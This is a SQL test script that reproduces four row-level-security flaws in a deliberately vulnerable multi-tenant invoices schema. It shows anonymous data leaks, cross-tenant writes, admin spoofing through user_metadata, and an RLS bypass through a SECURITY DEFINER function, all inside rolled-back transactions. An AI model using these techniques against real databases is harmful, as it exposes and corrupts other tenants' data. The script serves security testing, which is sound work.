-- Proves all 5 vulnerabilities reproduce against 01_vulnerable_schema.sql.
-- Exits 0 ONLY when every expected exploit succeeds.

-- Exploit 1: Unauthenticated anon reads both tenants' invoices + calls revenue RPC.
BEGIN;
SELECT set_config('request.jwt.claims', '{}', true);
SET LOCAL ROLE anon;
DO $$
DECLARE
    v_count int;
    v_rev bigint;
BEGIN
    SELECT count(*) INTO v_count FROM public.invoices;
    IF v_count <> 2 THEN
        RAISE EXCEPTION 'Expected anon leak of 2 invoices, got %', v_count;
    END IF;

    v_rev := public.get_org_revenue('bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb');
    IF v_rev <> 9500 THEN
        RAISE EXCEPTION 'Expected anon RPC leak of 9500, got %', v_rev;
    END IF;
    RAISE NOTICE 'REPRODUCED: anon read % invoices and stole Org Beta revenue (%)', v_count, v_rev;
END
$$;
ROLLBACK;

-- Exploit 2: user_a poisons Org Beta via cross-tenant INSERT and UPDATE org_id reassignment.
BEGIN;
SELECT set_config('request.jwt.claims', '{"sub":"11111111-1111-1111-1111-111111111111"}', true);
SET LOCAL ROLE authenticated;
DO $$
DECLARE
    v_updated int;
BEGIN
    INSERT INTO public.invoices (org_id, created_by, amount_cents, status)
    VALUES ('bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb', '22222222-2222-2222-2222-222222222222', 500, 'open');

    UPDATE public.invoices
    SET org_id = 'bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb'
    WHERE id = '10000000-0000-0000-0000-000000000001';
    GET DIAGNOSTICS v_updated = ROW_COUNT;
    IF v_updated <> 1 THEN
        RAISE EXCEPTION 'Expected cross-tenant UPDATE reassignment to affect 1 row, got %', v_updated;
    END IF;
    RAISE NOTICE 'REPRODUCED: user_a inserted forged invoice and reassigned inv_a into Org Beta';
END
$$;
ROLLBACK;

-- Exploit 3: user_a spoofs user_metadata.role = 'admin' and deletes Org Beta's invoice.
BEGIN;
SELECT set_config(
    'request.jwt.claims',
    '{"sub":"11111111-1111-1111-1111-111111111111","user_metadata":{"role":"admin"}}',
    true
);
SET LOCAL ROLE authenticated;
DO $$
DECLARE
    v_deleted int;
BEGIN
    DELETE FROM public.invoices WHERE id = '20000000-0000-0000-0000-000000000002';
    GET DIAGNOSTICS v_deleted = ROW_COUNT;
    IF v_deleted <> 1 THEN
        RAISE EXCEPTION 'Expected spoofed user_metadata DELETE to remove 1 row, got %', v_deleted;
    END IF;
    RAISE NOTICE 'REPRODUCED: user_a spoofed user_metadata.role=admin and deleted Org Beta invoice';
END
$$;
ROLLBACK;

-- Exploit 4: user_a reads Org Beta revenue via unprotected SECURITY DEFINER RPC.
BEGIN;
SELECT set_config('request.jwt.claims', '{"sub":"11111111-1111-1111-1111-111111111111"}', true);
SET LOCAL ROLE authenticated;
DO $$
DECLARE
    v_rev bigint;
BEGIN
    v_rev := public.get_org_revenue('bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb');
    IF v_rev <> 9500 THEN
        RAISE EXCEPTION 'Expected cross-tenant RPC leak of 9500, got %', v_rev;
    END IF;
    RAISE NOTICE 'REPRODUCED: user_a bypassed RLS via get_org_revenue RPC (%)', v_rev;
END
$$;
ROLLBACK;
